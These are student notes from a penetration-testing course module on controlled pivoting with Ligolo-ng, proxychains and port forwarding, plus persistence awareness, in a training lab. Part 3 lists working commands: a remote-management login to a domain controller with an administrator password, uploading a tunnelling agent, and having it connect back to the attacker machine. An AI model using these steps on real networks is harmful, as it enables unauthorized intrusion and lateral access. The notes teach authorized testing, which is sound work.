---
id: M11-STUDENT
title: M11 Student Notes
type: student-notes
status: validated
version: "1.0.0"
owner: TCOD
audience: [cadre, student]
export: include
last_reviewed: 2026-09-22
tags: [student-notes, pivoting, proxychains, ligolo-ng, port-forwarding, persistence-awareness, lab-03]
module: M11
reviewers:
  - technical-reviewer
  - instructional-reviewer
approved_by: TCOD
release_date: 2026-09-22
---

# M11 Student Notes

## Module Overview

M11 is the controlled post-access operations module for LAB-03. You have already worked through Active Directory initial access, post-compromise enumeration, post-compromise attacks, domain-compromise paths, and additional AD attack paths. M11 focuses on what happens when access exists but a target is not directly reachable from your source system.

The core lesson is simple:

```text
Access is not the same as reachability.
```

A pivot, proxy, route, or port forward may make an approved internal target reachable through an approved intermediary. That does not expand authorization. You still operate only against the assigned source system, pivot host, target, service, validation action, evidence requirement, and stop condition.

The required practical method is Ligolo-ng single-hop route-based pivoting. Proxychains and port forwarding are used as instructor demonstrations to compare other reachability methods. Persistence is covered as awareness and may include a short instructor-led demonstration if authorized.

---

## Operating Boundary

M11 remains inside the approved LAB-03 environment. Use only the source system, credentials, pivot host, internal target, and workflow assigned by the instructor.

This module does not authorize:

- broad internal scanning;
- arbitrary lateral movement;
- credential dumping;
- AD CS reuse;
- relay;
- data exfiltration;
- stealth or evasion;
- unrestricted post-exploitation;
- student-authored persistence scripts; or
- persistence reuse to regain or expand access.

> [!danger]
> Pivoting can make previously unreachable systems accessible. That does not expand authorization. The approved target list, evidence requirement, and stop condition still control the activity.

---

## M10 to M11 Transition

M10 showed that additional Active Directory attack paths can create identity impact through certificate issuance and patch-state exposure. You learned that AD security is not only about passwords, hashes, tickets, or database material.

M11 changes the operational question:

```text
What can I reach?
What am I allowed to reach?
What route, proxy, or forward makes that access possible?
What is the smallest approved validation?
What evidence is sufficient?
Where do I stop?
```

Key shift:

```text
M10:
Understand additional AD attack paths and trust failures.

M11:
Control reachability and post-access behavior through approved pivots.
```

---

# Part 1 — Post-Access Operating Model

## Access Is Not Reachability

A compromised account or host may give you access to one place, but it may not give your source system direct network reachability to every lab segment. Pivoting solves a reachability problem. It should not be treated as a general license to explore.

Use this mental model:

```text
Student source system
    |
    | direct approved access
    v
Approved intermediary / pivot host
    |
    | controlled pivoted reachability
    v
Approved internal target
```

| Concept | Meaning |
|---|---|
| Access | The ability to authenticate or execute from an approved context |
| Reachability | The ability to connect to a service or network through an allowed path |
| Pivot | Use of an approved intermediary to reach an approved target |
| Proxy | A mechanism that forwards selected tool traffic |
| Route | A network path that sends traffic through a controlled tunnel or interface |
| Port forward | A selected listener that forwards one service to another address and port |
| Validation | The smallest approved action proving the path works |
| Stop condition | The point where you record evidence, clean up or document final state, and stop |

## Approved M11 Workflow

```text
1. Confirm the approved source system.
2. Confirm the approved pivot host.
3. Confirm the approved internal target.
4. Choose or receive the approved pivot method.
5. Establish the approved route, proxy, or forward.
6. Validate reachability to one approved service.
7. Record evidence.
8. Tear down, clean up, or record lab-retirement status.
9. Stop.
```

> [!important]
> M11 is about controlled reachability. It is not a broad post-exploitation module.

## Student Decision Model

Before running any practical workflow, answer:

```text
What is the approved pivot host?
What internal target is approved?
Which port or service is approved for validation?
Is this a proxy-based path, a route-based path, or a single-service forward?
What evidence proves the path worked?
What action is explicitly prohibited?
Where does the workflow stop?
```

---

# Part 2 — LAB-03 M11 Topology

## Starting State

Your instructor validates the exact lab state. The working topology is:

| System | Role in M11 | Address pattern |
|---|---|---|
| Kali | Source system | LAB-03 source-network address |
| `hermanos-dc` | Approved pivot host | LAB-03 address plus internal-only M11 address |
| Debian M11 target | Approved internal-only validation target | Internal-only M11 address |

Expected baseline before pivoting:

```text
Kali can reach hermanos-dc.
hermanos-dc can reach the Debian target.
Kali cannot directly reach the Debian target.
```

If Kali can already reach the Debian target before the pivot, the lab topology is wrong for this exercise.

## Approved Validation Target

The approved validation is a small HTTP health page on the Debian M11 target.

Your instructor will provide the current lab value. The generic pattern is:

```text
http://<M11_INTERNAL_TARGET>/health.txt
```

Expected success indicator:

```text
CODEC-M11-PIVOT-TARGET:OK
```

> [!note]
> The M11 Debian web application uses the fixed threaded target package. It is designed for reliable classroom validation and uses HTTP/1.0 / connection-close behavior to avoid hanging or stale connection issues.

---

# Part 3 — Ligolo-ng Route-Based Pivoting

## Why Ligolo-ng Is the Primary Practical Method

Ligolo-ng is used as the main practical pivoting method because it supports a route-based mental model. After the tunnel is active, traffic to the approved target follows a route through a tunnel interface.

Model:

```text
Kali source system
    |
    | Ligolo-ng control path
    v
Approved pivot host
    |
    | routed tunnel access
    v
Approved internal target
```

## Ligolo-ng Concepts

| Concept | Student interpretation |
|---|---|
| Proxy component | The listener/control component on the source side |
| Agent component | The component associated with the approved pivot host |
| Tunnel interface | The local interface used for routed pivot traffic |
| Pivot route | The route that sends approved target traffic through the tunnel |
| Session | The active connection between proxy and agent |
| Validation target | The approved internal service or host used to prove reachability |
| Teardown | Stopping the tunnel and removing route/tool artifacts as directed |

> [!warning]
> A working pivot does not expand scope. It only creates a path to the approved validation target.

## Required Ligolo-ng Practical Flow

Your instructor will lead the exact lab commands. The required sequence is:

```text
1. Confirm approved pivot host and target.
2. Start the approved Ligolo-ng proxy component.
3. Connect the approved Ligolo-ng agent component.
4. Verify the agent sees the internal-only target network.
5. Create or confirm the approved tunnel interface.
6. Add only the approved target route.
7. Verify the tunnel is bound to the expected interface.
8. Verify the route uses the tunnel interface.
9. Validate the health page with curl.
10. Record evidence.
11. Stop and clean up.
```

## Route Discipline

The most important Ligolo-ng discipline is route specificity.

For this class workflow:

```text
Route only the approved M11 target.
Do not route the Ligolo control network.
Do not use broad autoroute selection in the assessed path.
```

You should be able to explain this in plain language:

```text
The control connection between Kali and the pivot host uses the LAB-03 network. Routing that same network through the tunnel can break the tunnel itself.
```

## Validation Standard

The approved validation is HTTP/curl, not ping.

Successful evidence must show:

```text
The route to the approved internal target uses the Ligolo interface.
The approved health page returns CODEC-M11-PIVOT-TARGET:OK.
```

The source address displayed by the Linux route table does not need to be forced. The important route condition is that the approved target uses the Ligolo tunnel interface.

## Ligolo-ng Stop Condition

Stop after one approved pivoted validation action. Do not continue into broad subnet scanning, additional hosts, lateral movement, credential dumping, persistence, relay, AD CS reuse, or unrelated internal exploration.

Approved endpoint:

```text
Single-hop pivoted access to the approved internal target was demonstrated, evidenced, and stopped.
```

## Ligolo-ng execution flow:

### I. Set variables on Kali

Run on Kali:

```bash
export KALI_LAB_IP="10.10.10.1"
export DC_IP="10.10.10.10"
export M11_TARGET="172.16.0.1"
```

Validate Kali interface state:

```bash
ip -br -4 addr
```

Expected relevant interfaces:

```text
ethX    10.10.10.1/24
```

The `10.10.10.1/24` address needs to be set on relevant interface connected to LAB 3. The final route validation only needs to show `dev ligolo`.

### II. Confirm pre-pivot state from Kali

Run on Kali:

```bash
ping -c 2 "$DC_IP"
curl -m 5 -v "http://$M11_TARGET/health.txt"
```

Expected result:

```text
10.10.10.10 responds.
172.16.0.1 does not return the health page before the pivot.
```

Do not continue if Kali can already reach `172.16.0.1` directly. That means the topology is wrong for the pivot exercise.

### III. Prepare the Kali working directory

Run on Kali:

```bash
mkdir -p ~/codec-m11-ligolo
cd ~/codec-m11-ligolo
```

Locate the Ligolo proxy and Windows agent binary:

```bash
command -v ligolo-proxy
find /usr -iname '*ligolo*agent*windows*amd64*.exe' 2>/dev/null
```

Expected locations:
```
/usr/bin/ligolo-proxy
/usr/share/ligolo-ng-common-binaries/ligolo-ng_agent_0.9.1_windows_amd64.exe
```

Copy the Windows agent into the working directory. Adjust the source path if your `find` output is different:

```bash
AGENT_SRC=$(find /usr -iname '*ligolo*agent*windows*amd64*.exe' 2>/dev/null | head -n 1)
cp "$AGENT_SRC" ./ligolo-agent.exe
ls -lh ./ligolo-agent.exe
```

### IV. Start Ligolo proxy on Kali

Run on Kali in Terminal 1:

```bash
cd ~/codec-m11-ligolo
sudo ligolo-proxy -selfcert -laddr 0.0.0.0:11601
```

Inside the Ligolo console, get the current certificate fingerprint:

```text
certificate_fingerprint
```

Copy the fingerprint. Use the fingerprint from the current proxy run only.

> [!warning]
> If the Ligolo proxy is restarted, get a new certificate fingerprint and use that new value when starting the agent.

### V. Connect to `hermanos-dc` from Kali

Open Kali Terminal 2:

```bash
export KALI_LAB_IP="10.10.10.1"
export DC_IP="10.10.10.10"
export M11_TARGET="172.16.0.1"

cd ~/codec-m11-ligolo
evil-winrm -i "$DC_IP" -u Administrator -p 'P@$$w0rd!'
```

Inside Evil-WinRM on `hermanos-dc`, create a staging directory:

```powershell
New-Item -ItemType Directory -Force -Path C:\ProgramData\CODEC-M11
Set-Location C:\ProgramData\CODEC-M11
```

Upload the Ligolo agent:

```powershell
upload ligolo-agent.exe C:\ProgramData\CODEC-M11\ligolo-agent.exe
```

Confirm the file exists:

```powershell
Get-ChildItem C:\ProgramData\CODEC-M11
```

Validate that `hermanos-dc` can reach the Ligolo proxy listener on Kali:

```powershell
Test-NetConnection 10.10.10.1 -Port 11601
```

Expected result:

```text
TcpTestSucceeded : True
```

### VI. Start the Ligolo agent on `hermanos-dc`

In the same Evil-WinRM session, set the Kali IP and the current fingerprint:

```powershell
$Kali = "10.10.10.1"
$Fingerprint = "<CURRENT_LIGOLO_CERTIFICATE_FINGERPRINT>"
```

Start the agent:

```powershell
C:\ProgramData\CODEC-M11\ligolo-agent.exe -connect "${Kali}:11601" -accept-fingerprint $Fingerprint
```

Expected agent-side output:

```text
Connection established
```

Leave this Evil-WinRM session open while the agent is running.

### VII. Select the session and verify agent interfaces

Return to the Ligolo console on Kali Terminal 1.

Select the agent session:

```text
session
```

Select the `LOSPOLLOS\Administrator@hermanos-dc` session.

Display the agent-side interfaces:

```text
ifconfig
```

Expected relevant interfaces:

```text
10.10.10.10/24
172.16.0.13/24
```

Do not continue unless the agent sees `172.16.0.13/24`.

### VIII. Create the Ligolo interface and add only the approved target route

In the Ligolo console:

```text
ifcreate --name ligolo
add_route --name ligolo --route 172.16.0.1/32
iflist
tunnel_start --tun ligolo
```

Expected `iflist` route state before or after tunnel start:

```text
ligolo    172.16.0.1/32
```

Do not add either of these routes:

```text
10.10.10.0/24
10.10.10.10/24
```

Those routes break the control path between Kali and the agent.

Validate tunnel binding:

```text
tunnel_list
```

Expected tunnel condition:

```text
INTERFACE = ligolo
STATUS    = Online
```

Do not continue until `tunnel_list` shows the agent bound to the `ligolo` interface.

### IX. Add the Kali host route through Ligolo

Open Kali Terminal 3:

```bash
sudo ip route replace 172.16.0.1/32 dev ligolo
ip route get 172.16.0.1
```

Expected condition:

```text
172.16.0.1 dev ligolo ...
```

The displayed `src` value does not need to be forced. In the tested lab, the working path may display a NAT-side source such as `10.0.2.15`. That is acceptable as long as the route uses `dev ligolo` and the health page returns successfully.

### X. Validate the pivoted web page

Run on Kali Terminal 3:

```bash
curl -4 --http1.1 --no-keepalive -m 10 -v http://172.16.0.1/health.txt
```

Expected successful result:

```text
HTTP/1.0 200 OK
Server: CODEC-M11-PivotTarget/1.1 Python/3.11.2
CODEC-M11-PIVOT-TARGET:OK
Target: 172.16.0.1/24
Purpose: controlled pivoted-reachability validation only
```

Optional browser check:

```bash
firefox http://172.16.0.1/
```

The approved M11 endpoint is reached when Kali can view the M11 Debian page through the Ligolo-ng pivot via `hermanos-dc`.

### XI. Evidence capture

Run on Kali:

```bash
mkdir -p ~/codec-m11-ligolo/evidence
{
  echo "=== Date ==="
  date
  echo
  echo "=== Route to M11 target ==="
  ip route get 172.16.0.1
  echo
  echo "=== Ligolo validation ==="
  curl -4 --http1.1 --no-keepalive -m 10 -s http://172.16.0.1/health.txt
} | tee ~/codec-m11-ligolo/evidence/m11-ligolo-pivot-evidence.txt
```

Review the evidence:

```bash
cat ~/codec-m11-ligolo/evidence/m11-ligolo-pivot-evidence.txt
```

The evidence should show:

```text
Route to 172.16.0.1 uses dev ligolo.
The health endpoint returns CODEC-M11-PIVOT-TARGET:OK.
```

### XII. Stop and clean up

In the Ligolo console:

```text
tunnel_stop
```

If `tunnel_stop` is not available or the console is unresponsive, stop the proxy with `Ctrl+C`.

On Kali:

```bash
sudo ip route del 172.16.0.1/32 dev ligolo 2>/dev/null || true
sudo ip link delete ligolo 2>/dev/null || true
```

On `hermanos-dc`, stop the agent with `Ctrl+C` in the Evil-WinRM session that is running it.

Optional artifact cleanup on `hermanos-dc`:

```powershell
Remove-Item -Force C:\ProgramData\CODEC-M11\ligolo-agent.exe
```

---

# Part 4 — Proxychains and Per-Tool Proxying

## Why Proxychains Matters

Proxychains is introduced as a supporting concept because some tools need to send their TCP traffic through a configured proxy. This helps you understand the difference between direct access, routed access, and proxied access.

Proxychains is not magic. It does not make every protocol work. It does not make every tool proxy-aware. It does not guarantee DNS resolution will behave as expected. It does not authorize scanning beyond the approved target.

Student takeaway:

```text
Proxychains can force some tool traffic through an approved proxy, but tool behavior, DNS handling, protocol support, and scope still matter.
```

## Proxychains Concepts

| Concept | Student interpretation |
|---|---|
| Local proxy listener | The local endpoint where tools send traffic |
| SOCKS proxy | A proxy type commonly used for TCP-based pivoting workflows |
| Proxychains configuration | The file or settings that tell tools where the proxy is |
| DNS handling | Name resolution may or may not follow the intended path |
| Tool compatibility | Some tools work well through proxies; others do not |
| Evidence | Output must show that access occurred through the approved proxy path |

## Demonstration Interpretation

Your instructor may demonstrate proxychains through an approved SOCKS path. In M11, proxychains is assessed as a concept and comparison point, not as the primary student practical.

Approved proof pattern:

```text
An approved TCP tool reaches the M11 health page through the configured proxy path.
```

Important lessons:

- Validate proxychains with curl.
- Do not use ping as proxy proof.
- Browser behavior may vary.
- Nmap through proxychains may produce misleading filtered results.
- Stop after the approved health page returns.

---

# Part 5 — Single-Service Port Forwarding

## What Port Forwarding Proves

Port forwarding exposes one selected service through an intermediary. It is narrower than a route-based pivot and easier to reason about when the objective is one service.

Model:

```text
Source system -> pivot host listener -> approved internal target service
```

In M11, the instructor may demonstrate Windows portproxy forwarding one approved service to the Debian health page.

## How It Differs from Ligolo-ng and Proxychains

| Method | What changes | Scope shape |
|---|---|---|
| Ligolo-ng | A route sends approved target traffic through a tunnel interface | Route-based reachability |
| Proxychains | A selected tool sends TCP traffic through a proxy | Per-tool proxying |
| Port forwarding | One listener forwards to one target service | Single-service access |

Evidence for port forwarding should show:

```text
A forward exists.
The local access path works.
The target health page is returned through the forward.
Cleanup removed the forward.
```

## Port Forward Stop Condition

Stop after the approved forwarded health page response is captured. Do not use the forward for additional services, broad browsing, scanning, credential activity, or lateral movement.

---

# Part 6 — Method Comparison

## Choosing the Smallest Method

Use this checklist:

```text
What target must be reached?
Is one service enough, or is routed access needed?
Does the tool support proxying?
Will DNS resolution follow the intended path?
Is the approved route narrower than the whole lab network?
What evidence proves the method used?
What stop condition applies?
```

| Method | Typical use | Limitation | M11 treatment |
|---|---|---|---|
| Direct access | Source can reach target directly | No pivoting lesson | Baseline comparison |
| Port forwarding | One service is enough | Narrow, service-specific | Instructor quick demo |
| SOCKS proxy | Selected tools can proxy TCP | Tool and DNS compatibility issues | Instructor quick demo |
| Proxychains | Force selected tools through a proxy | Not all tools/protocols work cleanly | Required supporting concept |
| Route-based tunnel | Traffic follows a route through a tunnel interface | Requires route discipline | Required Ligolo-ng practical |
| Multi-hop pivot | More than one intermediary | Complex and time-consuming | Not required in M11 |

---

# Part 7 — Persistence Awareness

## What Persistence Means

Persistence is the ability to maintain or regain access after an interruption such as logoff, session loss, reboot, credential rotation, process termination, cleanup, or other environmental change.

Contrast:

```text
Temporary access:
Access exists only while the current session, process, credential, or route remains available.

Persistent access:
An artifact, configuration, account, service, task, key, or other mechanism allows access to survive an interruption.
```

## Why Persistence Matters

Persistence matters because it changes incident impact. A one-time session may end when a process exits. A durable mechanism may survive normal cleanup steps, reboot, or user behavior.

You should be able to explain:

- why attackers value persistence;
- why defenders prioritize persistence discovery and removal;
- why authorized training restricts persistence activity;
- why reporting must describe persistence clearly; and
- why persistence is not automatically permitted after access is obtained.

> [!danger]
> Persistence can create durable access. In M11 it is allowed only as an instructor-directed LAB-03 demonstration, not as a student-controlled expansion path.

## Persistence Concept Families

| Concept family | What it means | M11 treatment |
|---|---|---|
| Account-based persistence | Access survives through account or group changes | Concept only unless instructor-approved |
| Service-based persistence | Access survives through a service or daemon | Instructor-directed demo only if approved |
| Scheduled execution | Access or execution recurs by schedule or trigger | Instructor-directed demo only if approved |
| Startup or logon trigger | Execution occurs during startup or logon | Concept only unless instructor-approved |
| Key or certificate persistence | Authentication material remains reusable | Concept only; do not reuse M10 material |
| Remote-access persistence | Continued access through remote-management path | Concept only unless instructor-approved |
| Stealthy persistence | Designed to hide from normal observation | Excluded |

## Persistence Awareness Demonstration

This demonstration is optional and instructor-directed. It may involve durable access capability only because LAB-03 closes after this module and the demonstration is explicitly approved.

The demonstration remains bounded:

```text
Approved lab only.
Instructor-directed only.
One preselected mechanism only.
No stealth.
No evasion.
No privilege-escalation objective.
No credential dumping.
No expansion of access.
No use to continue operations.
Evidence collected.
Cleanup performed or lab retired.
Stop condition enforced.
```

Student rules:

- Do not write persistence scripts.
- Do not modify persistence scripts.
- Do not create arbitrary users.
- Do not modify privileged group membership.
- Do not create scheduled tasks.
- Do not create registry entries.
- Do not use the demonstration to regain access.
- Observe, validate approved indicators, collect evidence, and stop.

If student follow-along is allowed, it occurs only when the instructor explicitly permits it, time allows, and the approved artifact is hosted through the shared course Gitea workflow.

## Persistence Stop Condition

Approved endpoint:

```text
One approved persistence concept was demonstrated, evidenced, cleaned up or retired with the lab, and stopped.
```

---

# Part 8 — Evidence and Reporting

## M11 Evidence Standard

Record:

| Evidence field | Required value |
|---|---|
| Source system | Approved student source system |
| Approved pivot host | Instructor-approved LAB-03 intermediary |
| Approved internal target | Instructor-approved LAB-03 target or service |
| Method | Ligolo-ng, proxychains demonstration, port-forward demonstration, or persistence-awareness demonstration |
| Route/proxy/forward evidence | Configuration, interface, route, session, listener, or rule proof without secrets |
| Validation action | One approved service or reachability check |
| Result | Success, failure, or controlled partial result |
| Sensitive artifact reference | Path or placeholder reference only, if applicable |
| Interpretation | Why this proves controlled reachability or persistence behavior |
| Stop note | Confirmation that no further action was taken |
| Cleanup / retirement note | Tunnel stopped, artifact removed, forward removed, or LAB-03 retirement recorded |

Do not paste credentials, reusable tokens, private keys, persistence payloads, live callback details, or sensitive tunnel material into general notes.

## Good Pivoting Finding Language

```text
A controlled pivot path allowed the approved source system to reach an internal LAB-03 target through an approved intermediary. The activity validated reachability only and did not expand into broad internal exploration.
```

## Good Persistence Finding Language

```text
An instructor-directed LAB-03 demonstration showed how a durable access mechanism can survive a selected interruption condition. The mechanism was bounded, evidenced, and removed or retired with the lab.
```

## Good Non-Expansion Language

```text
The pivoted path was not used for broad scanning, credential collection, lateral movement, stealth, evasion, data exfiltration, or additional post-exploitation activity.
```

---

# Troubleshooting and Fallback Guidance

## Common Pivoting Issues

| Symptom | Likely interpretation | Instructor response |
|---|---|---|
| Tunnel connects but target is unreachable | Route, interface, firewall, or target issue | Confirm approved route and target state |
| Proxychains starts but tool fails | Tool does not behave well through proxy | Use fallback validation method |
| DNS fails through proxy | Name resolution is not following intended path | Use approved name/IP handling guidance |
| One service works but another fails | Service exposure differs by port | Stay with approved validation service |
| Route exists but no traffic flows | Wrong interface or route specificity | Re-check route table and tunnel state |
| Output is slow or incomplete | Pivoted access changes timing and visibility | Use bounded timing and evidence expectations |
| Persistence demo survives unexpectedly after cleanup | Artifact removal incomplete | Follow cleanup or lab-retirement plan |

Fallback evidence should still answer:

```text
What was the approved method?
What was the approved target?
What worked or failed?
What evidence supports the conclusion?
Where did the student stop?
```

---

# Required, Optional, and Excluded Model

| Method family | Classification | Reason |
|---|---|---|
| Pivoting theory | Required core | Students must understand reachability before tools |
| LAB-03 topology validation | Required core | Confirms the exercise is meaningful |
| Ligolo-ng single-hop pivot | Required core | Main practical route-based pivoting workflow |
| Proxychains | Required supporting concept / instructor quick demo | Common proxy workflow and tool-behavior lesson |
| Port forwarding | Instructor quick demo | Helps method selection without becoming tool sprawl |
| Persistence concepts | Required awareness | Students must recognize and report durable access risk |
| Durable persistence demonstration | Optional instructor-directed | Approved because LAB-03 closes after M11 |
| Broad internal scanning | Excluded | Too open-ended for M11 |
| Credential dumping | Excluded | Owned by prior modules and not M11 purpose |
| Relay | Excluded | Not part of M11 objective |
| AD CS reuse | Excluded | M10 boundary remains closed |
| Stealth and evasion | Excluded | Not required for course objectives |
| Unapproved lateral movement | Excluded | M11 validates reachability, not unrestricted movement |

---

# Module Summary

M11 teaches that post-access operations must remain controlled. Pivoting and proxying solve reachability problems, but they do not expand authorization. Ligolo-ng provides a practical route-based pivoting model, while proxychains and port forwarding demonstrate narrower alternative ways to reach the same approved service.

Persistence is introduced as a serious risk area. The course may demonstrate one durable access concept because LAB-03 closes after this module, but persistence remains instructor-directed, bounded, evidenced, and cleaned up or retired with the lab.

Final takeaway:

```text
Post-access operations are governed by reachability, authorization, evidence, and stop conditions.
```

---

# Self-Check Questions

1. Why is access not the same as reachability?
2. What is the role of an approved pivot host?
3. What does proxychains help with?
4. Why do some tools fail through proxychains?
5. What makes Ligolo-ng useful for route-based pivoting?
6. Why is single-hop pivoting the required M11 practical scope?
7. What evidence proves a pivoted path worked?
8. Why does a working pivot not expand authorization?
9. How is port forwarding narrower than route-based pivoting?
10. What does persistence mean?
11. Why is persistence instructor-directed in M11?
12. What must happen after a persistence demonstration?
13. Which activities remain excluded from M11?

---

# Readiness Criteria

You are ready to complete LAB-03 when you can:

- explain the difference between access and reachability;
- describe proxying, forwarding, and route-based pivoting at a high level;
- explain when proxychains is useful and when it may fail;
- explain the Ligolo-ng single-hop pivoting model;
- validate one approved pivoted path without expanding scope;
- collect evidence without exposing secrets or reusable access material;
- troubleshoot common proxy and route issues;
- define persistence and explain why it matters;
- describe the approved persistence demonstration boundary;
- record cleanup or lab-retirement status; and
- stop after the approved M11 endpoint.
